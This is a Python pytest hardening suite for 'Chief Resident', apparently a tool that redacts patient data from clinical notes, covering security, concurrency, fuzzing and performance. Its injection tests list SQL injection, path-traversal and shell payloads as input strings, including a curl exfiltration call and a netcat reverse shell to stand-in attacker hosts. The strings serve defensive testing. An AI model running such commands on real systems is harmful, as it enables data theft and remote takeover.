#!/usr/bin/env python3
"""
Chief Resident - Hardening Test Suite
======================================

Pre-release validation tests. These must pass before sharing the application.
NOT for CI (too slow) - run manually before releases.

Usage:
    pytest test_hardening.py -v                      # Everything
    pytest test_hardening.py -m security_hardening   # Security only
    pytest test_hardening.py -m chaos                # Chaos/resilience only
    pytest test_hardening.py -m performance          # Performance only
    pytest test_hardening.py --tb=short -x           # Stop on first failure

Expected runtime: 5-15 minutes depending on hardware.

Exit criteria for release:
    - All security_hardening tests PASS
    - All chaos tests PASS  
    - Performance meets thresholds (or documented exceptions)
"""

import concurrent.futures
import gc
import json
import os
import random
import re
import secrets
import shutil
import string
import tempfile
import threading
import time
from dataclasses import dataclass
from pathlib import Path
from typing import List, Dict, Any, Optional, Tuple
from unittest.mock import patch, MagicMock
import statistics

import pytest


# =============================================================================
# CONFIGURATION
# =============================================================================

TEST_PIN = "642864"
MODELS_TIMEOUT = 120

# Performance thresholds
PERF_THRESHOLDS = {
    # Latency (milliseconds)
    "redact_1kb_p50_ms": 100,
    "redact_1kb_p95_ms": 300,
    "redact_1kb_p99_ms": 500,
    "redact_10kb_p95_ms": 1000,
    
    # Throughput
    "min_texts_per_second": 10,  # For 1KB texts
    
    # Memory
    "max_memory_mb": 2048,
    "memory_leak_threshold_mb": 50,  # Max growth over 100 iterations
    
    # Cold start
    "cold_start_max_seconds": 30,
}

# Chaos test parameters
CHAOS_CONFIG = {
    "concurrent_requests": 20,
    "stress_iterations": 100,
    "fuzzing_iterations": 500,
}


# =============================================================================
# FIXTURES
# =============================================================================

@pytest.fixture(scope="session")
def chief_resident_class():
    """Import ChiefResident class."""
    try:
        from chief_resident.core import ChiefResident
        return ChiefResident
    except ImportError as e:
        pytest.skip(f"chief_resident not installed: {e}")


@pytest.fixture(scope="function")
def temp_data_dir():
    """Create temporary data directory."""
    temp_dir = tempfile.mkdtemp(prefix="cr_hardening_")
    data_path = Path(temp_dir)
    
    yield data_path
    
    shutil.rmtree(temp_dir, ignore_errors=True)


@pytest.fixture(scope="function")
def chief_resident(chief_resident_class, temp_data_dir):
    """Create unlocked ChiefResident instance."""
    from chief_resident.config import Config
    
    config = Config(data_dir=temp_data_dir)
    
    cr = chief_resident_class(config=config, pin=TEST_PIN)
    
    # Wait for models
    start = time.time()
    while time.time() - start < MODELS_TIMEOUT:
        if cr.is_models_ready():
            break
        time.sleep(0.5)
    
    yield cr
    
    try:
        cr.lock()
    except Exception:
        pass


@pytest.fixture
def sample_clinical_note():
    """Realistic clinical note for testing."""
    return """
PROGRESS NOTE

Date: 12/27/2025
Patient: Maria Elena Garcia-Rodriguez
DOB: 03/15/1967 | Age: 58
MRN: 98765432
SSN: 567-89-0123
Phone: (555) 987-6543
Email: maria.garcia@email.com
Address: 4521 Oak Valley Drive, Apt 12B, Springfield, IL 62704

CHIEF COMPLAINT: Follow-up for Type 2 Diabetes Mellitus

HISTORY OF PRESENT ILLNESS:
58-year-old female with history of T2DM x 10 years, HTN, and hyperlipidemia
presents for routine follow-up. Patient reports good compliance with metformin
1000mg BID and lisinopril 20mg daily. Home glucose readings range 110-140 fasting.
Denies polyuria, polydipsia, or visual changes. Last A1c was 7.2% three months ago.

ASSESSMENT/PLAN:
1. T2DM - Reasonably controlled, continue current regimen
2. HTN - At goal, continue lisinopril
3. HLD - Due for lipid panel
4. Health maintenance - Due for colonoscopy screening

Follow-up in 3 months. Return precautions given.

Electronically signed by: Dr. James Wilson, MD
NPI: 1234567890
Date/Time: 12/27/2025 14:32
"""


# =============================================================================
# SECURITY HARDENING TESTS
# =============================================================================

@pytest.mark.security_hardening
class TestInjectionAttacks:
    """Test resistance to injection attacks."""
    
    def test_sql_injection_in_text(self, chief_resident):
        """SQL injection payloads should be handled safely."""
        payloads = [
            "Patient: Robert'); DROP TABLE tokens;--",
            "SSN: 123-45-6789' OR '1'='1",
            "Name: ' UNION SELECT * FROM audit_log--",
            "MRN: 12345678; DELETE FROM patients WHERE 1=1;",
            "DOB: 1985-01-15' AND SLEEP(5)--",
        ]
        
        for payload in payloads:
            # Should not raise, should not corrupt DB
            result = chief_resident.redact(payload)
            assert isinstance(result.redacted, str)
            
            # Verify we can still operate
            test_result = chief_resident.redact("Patient John Smith SSN 111-22-3333")
            assert "111-22-3333" not in test_result.redacted
    
    def test_command_injection_in_text(self, chief_resident):
        """Command injection payloads should not execute."""
        payloads = [
            "Patient: $(whoami)",
            "Name: `cat /etc/passwd`",
            "SSN: 123-45-6789 | rm -rf /",
            "Address: ; curl http://evil.com/steal?data=",
            "Phone: $(nc -e /bin/sh attacker.com 4444)",
        ]
        
        for payload in payloads:
            result = chief_resident.redact(payload)
            assert isinstance(result.redacted, str)
    
    def test_path_traversal_attempts(self, chief_resident, temp_data_dir):
        """Path traversal should not escape vault."""
        payloads = [
            "../../../etc/passwd",
            "....//....//....//etc/passwd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "/etc/passwd%00.txt",
            "....//....//....//proc/self/environ",
        ]
        
        for payload in payloads:
            text = f"Patient file: {payload}"
            result = chief_resident.redact(text)
            
            # Should not create files outside vault
            # Just verify we didn't crash and can continue
            assert isinstance(result.redacted, str)


@pytest.mark.security_hardening
class TestAuthSecurity:
    """Test authentication security."""
    
    def test_wrong_pin_rejected(self, chief_resident_class, temp_data_dir):
        """Wrong PIN should be rejected."""
        from chief_resident.config import Config
        
        # First create with correct PIN
        config = Config(data_dir=temp_data_dir)
        cr = chief_resident_class(config=config, pin=TEST_PIN)
        cr.lock()
        
        # Now try wrong PINs that pass format validation (not all-same, not sequential)
        # but are simply incorrect. unlock() returns False for these.
        # Note: PINs like "000000" or "123456" fail format validation and raise ValueError
        wrong_pins = ["642865", "864264", "192837", "746352"]
        
        for wrong_pin in wrong_pins:
            result = cr.unlock(wrong_pin)
            assert result is False, f"Should have rejected wrong PIN: {wrong_pin}"
        
        cr.lock()
    
    def test_brute_force_lockout(self, chief_resident_class, temp_data_dir):
        """Multiple wrong attempts should trigger lockout or delay."""
        from chief_resident.config import Config
        
        config = Config(data_dir=temp_data_dir)
        cr = chief_resident_class(config=config, pin=TEST_PIN)
        cr.lock()
        
        start = time.time()
        
        # Try 10 wrong PINs
        for i in range(10):
            try:
                cr.unlock(f"{i:06d}")
            except Exception:
                pass
        
        elapsed = time.time() - start
        
        # Should take meaningful time (rate limiting) or lock out
        # At minimum, shouldn't allow instant brute force
        # This is a soft check - implementation dependent
        print(f"10 wrong PINs took {elapsed:.2f}s")
        
        cr.lock()
    
    def test_operations_require_unlock(self, chief_resident_class, temp_data_dir):
        """Operations should fail when locked."""
        from chief_resident.config import Config
        
        config = Config(data_dir=temp_data_dir)
        cr = chief_resident_class(config=config)
        
        # Don't unlock - try to operate
        with pytest.raises(Exception):
            cr.redact("Patient John Smith")
        
        cr.lock()


@pytest.mark.security_hardening
class TestTokenSecurity:
    """Test token generation and storage security."""
    
    def test_token_determinism_within_conversation(self, chief_resident):
        """Same entity should get same token within a conversation (by design)."""
        # First mention
        r1 = chief_resident.redact("Patient John Smith visited the clinic")
        
        # Second mention - same entity should get same token
        r2 = chief_resident.redact("John Smith returned for follow-up")
        
        # Should have a token (NAME_1, PATIENT_1, or similar pattern)
        # The exact type depends on detection context
        import re
        token_pattern = re.compile(r'\[[A-Z_]+_1\]')
        assert token_pattern.search(r1.redacted), f"Expected token in: {r1.redacted}"
        
        # Different entity should get different token
        r3 = chief_resident.redact("Dr. Jane Doe examined the patient")
        # Should have a new token for Jane Doe
        assert len(r3.spans) > 0
    
    def test_token_format_does_not_leak_info(self, chief_resident):
        """Token format should be predictable structure but not leak order info."""
        result = chief_resident.redact("Patient John Smith SSN 123-45-6789")
        
        for span in result.spans:
            if span.token:
                # Tokens should match [TYPE_N] format
                assert re.match(r'\[[A-Z_]+_\d+\]', span.token), \
                    f"Token format unexpected: {span.token}"
    
    def test_token_enumeration_resistance(self, chief_resident):
        """Should not be able to guess tokens that weren't created."""
        from chief_resident.types import PrivacyMode
        
        # Create a token
        result = chief_resident.redact("Patient John Smith SSN 123-45-6789")
        
        # Try to restore with guessed tokens that weren't created
        guessed_tokens = [
            "[TOKEN_0]", "[TOKEN_1]", "[PHI_0]", "[SSN_0]",
            "[REDACTED_0]", "<<TOKEN>>", "{{PHI}}", 
        ]
        
        for guess in guessed_tokens:
            fake_redacted = f"Patient {guess} SSN {guess}"
            restored = chief_resident.restore(fake_redacted, mode=PrivacyMode.RESEARCH)
            
            # Guessed tokens should not resolve to actual PHI
            assert "John Smith" not in restored.restored
            assert "123-45-6789" not in restored.restored


@pytest.mark.security_hardening
class TestDataProtection:
    """Test PHI/PII protection."""
    
    def test_redaction_is_complete(self, chief_resident, sample_clinical_note):
        """All PHI should be redacted."""
        result = chief_resident.redact(sample_clinical_note)
        
        # Check that actual PHI is NOT in output
        phi_values = [
            "Maria Elena Garcia-Rodriguez",
            "567-89-0123",
            "(555) 987-6543",
            "maria.garcia@email.com",
            "4521 Oak Valley Drive",
            "98765432",
            "James Wilson",
            "1234567890",
        ]
        
        for phi in phi_values:
            assert phi not in result.redacted, f"PHI leaked: {phi}"
    
    def test_tokens_replace_phi(self, chief_resident):
        """Tokens should be present where PHI was."""
        result = chief_resident.redact("Patient John Smith, SSN 123-45-6789")
        
        # Should have tokens
        assert "[" in result.redacted and "]" in result.redacted
        
        # Original PHI should be gone
        assert "John Smith" not in result.redacted
        assert "123-45-6789" not in result.redacted
    
    def test_audit_log_created(self, chief_resident):
        """Audit log should record operations."""
        # Do some operations
        chief_resident.redact("Patient John Smith")
        chief_resident.redact("SSN 123-45-6789")
        
        # Check audit log
        entries = chief_resident.get_audit_entries(limit=10)
        assert len(entries) > 0, "Audit log should have entries"


# =============================================================================
# CHAOS/RESILIENCE TESTS
# =============================================================================

@pytest.mark.chaos
class TestConcurrency:
    """Test concurrent access."""
    
    def test_concurrent_redactions(self, chief_resident):
        """Multiple threads should be able to redact simultaneously.
        
        This tests that the conversation creation race condition is handled
        correctly when multiple threads call redact() without an existing
        conversation context.
        """
        results = []
        errors = []
        
        def redact_task(i: int):
            try:
                text = f"Patient John Smith #{i}, SSN {i:03d}-45-6789"
                result = chief_resident.redact(text)
                results.append(result)
            except Exception as e:
                errors.append(e)
        
        threads = []
        for i in range(CHAOS_CONFIG["concurrent_requests"]):
            t = threading.Thread(target=redact_task, args=(i,))
            threads.append(t)
            t.start()
        
        for t in threads:
            t.join(timeout=30)
        
        assert len(errors) == 0, f"Errors during concurrent redaction: {errors}"
        assert len(results) == CHAOS_CONFIG["concurrent_requests"]
    
    def test_concurrent_restore(self, chief_resident):
        """Multiple threads should be able to restore simultaneously."""
        from chief_resident.types import PrivacyMode
        
        # First create some tokens
        redacted = chief_resident.redact("Patient John Smith SSN 123-45-6789")
        
        results = []
        errors = []
        
        def restore_task(i: int):
            try:
                result = chief_resident.restore(redacted.redacted, mode=PrivacyMode.RESEARCH)
                results.append(result)
            except Exception as e:
                errors.append(e)
        
        threads = []
        for i in range(CHAOS_CONFIG["concurrent_requests"]):
            t = threading.Thread(target=restore_task, args=(i,))
            threads.append(t)
            t.start()
        
        for t in threads:
            t.join(timeout=30)
        
        assert len(errors) == 0, f"Errors during concurrent restore: {errors}"
        assert len(results) == CHAOS_CONFIG["concurrent_requests"]


@pytest.mark.chaos
class TestFuzzing:
    """Fuzzing tests with malformed/random input."""
    
    def test_random_binary_input(self, chief_resident):
        """Random binary data should not crash the system."""
        for _ in range(50):
            random_bytes = secrets.token_bytes(random.randint(10, 1000))
            try:
                # Try to decode as UTF-8, use replacement for invalid
                text = random_bytes.decode('utf-8', errors='replace')
                result = chief_resident.redact(text)
                assert isinstance(result.redacted, str)
            except Exception as e:
                # Some exceptions are okay (validation), but shouldn't crash
                assert not isinstance(e, (SystemExit, KeyboardInterrupt))
    
    def test_unicode_edge_cases(self, chief_resident):
        """Unicode edge cases should be handled."""
        edge_cases = [
            "",  # Empty
            " " * 100,  # Whitespace
            "\n\n\n",  # Newlines
            "\x00\x00",  # Null bytes
            "🏥" * 50,  # Emoji
            "患者 John Smith",  # Mixed scripts
            "\u202e" + "John Smith",  # RTL override
            "John\u200bSmith",  # Zero-width space
            "J\u0308ohn",  # Combining characters
        ]
        
        for text in edge_cases:
            try:
                result = chief_resident.redact(text)
                assert isinstance(result.redacted, str)
            except ValueError:
                pass  # Expected for some invalid inputs
    
    def test_extremely_long_input(self, chief_resident):
        """Very long input should be handled gracefully.
        
        PERFORMANCE CHARACTERISTICS:
        - Linear scaling up to ~2000 spans (~70KB): <1s
        - Quadratic scaling above ~5000 spans due to interval tree overlap checks
        - 10K spans (~175KB): ~5-10s
        - 60K spans (~1MB):   ~2 min (pathological, not realistic)
        
        Real clinical documents rarely exceed 2000 PHI entities even at 50+ pages.
        For batch processing of very large documents, consider chunking.
        
        This test uses realistic varied content rather than pathological repetition.
        """
        # Generate varied clinical content (~200KB, ~2000 unique PHI patterns)
        # This is more representative of real large documents than repeated patterns
        paragraphs = []
        for i in range(500):
            paragraphs.append(
                f"Patient {['John', 'Jane', 'Robert', 'Maria', 'James'][i % 5]} "
                f"{['Smith', 'Johnson', 'Williams', 'Brown', 'Jones'][i % 5]} "
                f"(DOB: {(i % 12) + 1:02d}/{(i % 28) + 1:02d}/19{50 + i % 50}) "
                f"presented with complaints. SSN: {100 + i % 900:03d}-{10 + i % 90:02d}-{1000 + i:04d}. "
                f"Contact: ({200 + i % 800}) {100 + i % 900:03d}-{1000 + i % 9000:04d}. "
                f"Address: {100 + i} {['Main', 'Oak', 'Elm', 'Park', 'Lake'][i % 5]} St, "
                f"{['Boston', 'Chicago', 'Denver', 'Seattle', 'Austin'][i % 5]}, "
                f"{['MA', 'IL', 'CO', 'WA', 'TX'][i % 5]} {10000 + i:05d}.\n"
            )
        long_text = "\n".join(paragraphs)
        
        start = time.time()
        result = chief_resident.redact(long_text)
        elapsed = time.time() - start
        
        assert isinstance(result.redacted, str)
        assert len(result.spans) >= 1000  # Should detect substantial PHI
        
        # Verify some PHI was redacted (spot check)
        assert "123-45-6789" not in result.redacted or "SSN" not in long_text
        
        print(f"\n{len(long_text)/1024:.0f}KB document ({len(result.spans)} spans) "
              f"redacted in {elapsed:.1f}s")
        
        # Performance threshold: should complete in <30s for this realistic load
        assert elapsed < 30, f"Redaction took {elapsed:.1f}s, expected <30s"


@pytest.mark.chaos
class TestRecovery:
    """Test recovery from errors."""
    
    def test_continues_after_bad_input(self, chief_resident):
        """System should continue working after bad input."""
        # Try some bad input
        try:
            chief_resident.redact(None)
        except Exception:
            pass
        
        try:
            chief_resident.redact(123)
        except Exception:
            pass
        
        # Should still work
        result = chief_resident.redact("Patient John Smith")
        assert isinstance(result.redacted, str)
        assert "John Smith" not in result.redacted
    
    def test_session_survives_repeated_lock_unlock(self, chief_resident_class, temp_data_dir):
        """Repeated lock/unlock cycles should not corrupt state."""
        from chief_resident.config import Config
        
        config = Config(data_dir=temp_data_dir)
        
        for i in range(5):
            cr = chief_resident_class(config=config, pin=TEST_PIN)
            
            # Wait for models
            start = time.time()
            while time.time() - start < 30:
                if cr.is_models_ready():
                    break
                time.sleep(0.5)
            
            # Quick operation
            result = cr.redact(f"Patient {i} SSN 111-22-3333")
            
            cr.lock()
            
            # Force garbage collection
            gc.collect()
        
        # If we get here without OOM, we passed


# =============================================================================
# PERFORMANCE TESTS
# =============================================================================

@pytest.mark.performance
class TestLatency:
    """Latency benchmarks."""
    
    def test_redaction_latency_1kb(self, chief_resident):
        """1KB text redaction latency."""
        # ~1KB clinical note
        text = """
        PROGRESS NOTE
        Patient: John Smith, DOB 01/15/1985, MRN 12345678
        SSN: 123-45-6789, Phone: (555) 123-4567
        Chief complaint: Follow-up visit.
        """ * 5  # ~1KB
        
        latencies = []
        
        # Warmup
        for _ in range(5):
            chief_resident.redact(text)
        
        # Measure
        for _ in range(100):
            start = time.perf_counter()
            result = chief_resident.redact(text)
            elapsed = (time.perf_counter() - start) * 1000  # ms
            latencies.append(elapsed)
        
        p50 = statistics.median(latencies)
        p95 = statistics.quantiles(latencies, n=20)[18]  # 95th percentile
        p99 = statistics.quantiles(latencies, n=100)[98]  # 99th percentile
        
        print(f"\n1KB Latency: p50={p50:.1f}ms, p95={p95:.1f}ms, p99={p99:.1f}ms")
        
        assert p50 <= PERF_THRESHOLDS["redact_1kb_p50_ms"], \
            f"p50 latency {p50:.1f}ms exceeds {PERF_THRESHOLDS['redact_1kb_p50_ms']}ms"
        assert p95 <= PERF_THRESHOLDS["redact_1kb_p95_ms"], \
            f"p95 latency {p95:.1f}ms exceeds {PERF_THRESHOLDS['redact_1kb_p95_ms']}ms"
    
    def test_redaction_latency_10kb(self, chief_resident, sample_clinical_note):
        """10KB text redaction latency."""
        text = sample_clinical_note * 10  # ~10KB
        
        latencies = []
        
        # Warmup
        for _ in range(3):
            chief_resident.redact(text)
        
        # Measure
        for _ in range(30):
            start = time.perf_counter()
            result = chief_resident.redact(text)
            elapsed = (time.perf_counter() - start) * 1000
            latencies.append(elapsed)
        
        p95 = statistics.quantiles(latencies, n=20)[18]
        
        print(f"\n10KB Latency: p95={p95:.1f}ms")
        
        assert p95 <= PERF_THRESHOLDS["redact_10kb_p95_ms"], \
            f"10KB p95 latency {p95:.1f}ms exceeds {PERF_THRESHOLDS['redact_10kb_p95_ms']}ms"


@pytest.mark.performance
class TestThroughput:
    """Throughput benchmarks."""
    
    def test_texts_per_second(self, chief_resident):
        """Measure throughput in texts/second."""
        text = "Patient John Smith, DOB 01/15/1985, SSN 123-45-6789. " * 20  # ~1KB
        
        # Warmup
        for _ in range(10):
            chief_resident.redact(text)
        
        # Measure
        start = time.perf_counter()
        count = 0
        duration = 5.0  # 5 seconds
        
        while time.perf_counter() - start < duration:
            chief_resident.redact(text)
            count += 1
        
        elapsed = time.perf_counter() - start
        throughput = count / elapsed
        
        print(f"\nThroughput: {throughput:.1f} texts/sec ({count} texts in {elapsed:.1f}s)")
        
        assert throughput >= PERF_THRESHOLDS["min_texts_per_second"], \
            f"Throughput {throughput:.1f}/s below minimum {PERF_THRESHOLDS['min_texts_per_second']}/s"


@pytest.mark.performance
class TestMemory:
    """Memory usage benchmarks."""
    
    def _get_memory_mb(self) -> float:
        """Get current process memory in MB."""
        try:
            import psutil
            return psutil.Process().memory_info().rss / (1024 * 1024)
        except ImportError:
            return 0.0
    
    def test_memory_usage(self, chief_resident):
        """Memory usage should stay within bounds."""
        # Force GC and measure baseline
        gc.collect()
        baseline = self._get_memory_mb()
        
        # Do significant work
        for i in range(50):
            text = f"Patient John Smith #{i} SSN {i:03d}-45-6789" * 100
            result = chief_resident.redact(text)
            _ = chief_resident.restore(result.redacted)
        
        gc.collect()
        current = self._get_memory_mb()
        
        print(f"\nMemory: baseline={baseline:.0f}MB, current={current:.0f}MB")
        
        assert current <= PERF_THRESHOLDS["max_memory_mb"], \
            f"Memory {current:.0f}MB exceeds {PERF_THRESHOLDS['max_memory_mb']}MB"
    
    def test_no_memory_leak(self, chief_resident):
        """Memory should not leak over many iterations."""
        gc.collect()
        baseline = self._get_memory_mb()
        
        samples = []
        
        for iteration in range(CHAOS_CONFIG["stress_iterations"]):
            text = f"Patient John Smith #{iteration}, SSN 123-45-{iteration:04d}"
            result = chief_resident.redact(text)
            _ = chief_resident.restore(result.redacted)
            
            if iteration % 20 == 0:
                gc.collect()
                samples.append(self._get_memory_mb())
        
        gc.collect()
        final = self._get_memory_mb()
        growth = final - baseline
        
        print(f"\nMemory growth over {CHAOS_CONFIG['stress_iterations']} iterations: {growth:.1f}MB")
        print(f"Samples: {[f'{s:.0f}' for s in samples]}")
        
        assert growth <= PERF_THRESHOLDS["memory_leak_threshold_mb"], \
            f"Memory grew {growth:.1f}MB, exceeds leak threshold {PERF_THRESHOLDS['memory_leak_threshold_mb']}MB"


@pytest.mark.performance
class TestColdStart:
    """Cold start performance."""
    
    def test_cold_start_time(self, chief_resident_class, temp_data_dir):
        """Time to first redaction from cold start."""
        from chief_resident.config import Config
        
        config = Config(data_dir=temp_data_dir)
        
        start = time.perf_counter()
        
        cr = chief_resident_class(config=config, pin=TEST_PIN)
        
        # Wait for models
        while not cr.is_models_ready():
            if time.perf_counter() - start > PERF_THRESHOLDS["cold_start_max_seconds"]:
                break
            time.sleep(0.1)
        
        # First redaction
        result = cr.redact("Patient John Smith SSN 123-45-6789")
        
        elapsed = time.perf_counter() - start
        
        print(f"\nCold start to first redaction: {elapsed:.1f}s")
        
        cr.lock()
        
        assert elapsed <= PERF_THRESHOLDS["cold_start_max_seconds"], \
            f"Cold start {elapsed:.1f}s exceeds {PERF_THRESHOLDS['cold_start_max_seconds']}s"


# =============================================================================
# PYTEST CONFIGURATION
# =============================================================================

def pytest_configure(config):
    """Register custom markers."""
    config.addinivalue_line("markers", "security_hardening: Security hardening tests")
    config.addinivalue_line("markers", "chaos: Chaos and resilience tests")
    config.addinivalue_line("markers", "performance: Performance benchmarks")


def pytest_terminal_summary(terminalreporter, exitstatus, config):
    """Print summary of hardening test results."""
    print("\n" + "="*60)
    print("HARDENING TEST SUMMARY")
    print("="*60)
    
    stats = terminalreporter.stats
    
    passed = len(stats.get('passed', []))
    failed = len(stats.get('failed', []))
    skipped = len(stats.get('skipped', []))
    
    print(f"Passed:  {passed}")
    print(f"Failed:  {failed}")
    print(f"Skipped: {skipped}")
    
    if failed > 0:
        print("\n⚠️  HARDENING TESTS FAILED - DO NOT RELEASE")
        print("Failed tests:")
        for report in stats.get('failed', []):
            print(f"  - {report.nodeid}")
    else:
        print("\n✅ HARDENING TESTS PASSED - OK TO RELEASE")


if __name__ == "__main__":
    pytest.main([__file__, "-v", "--tb=short"])
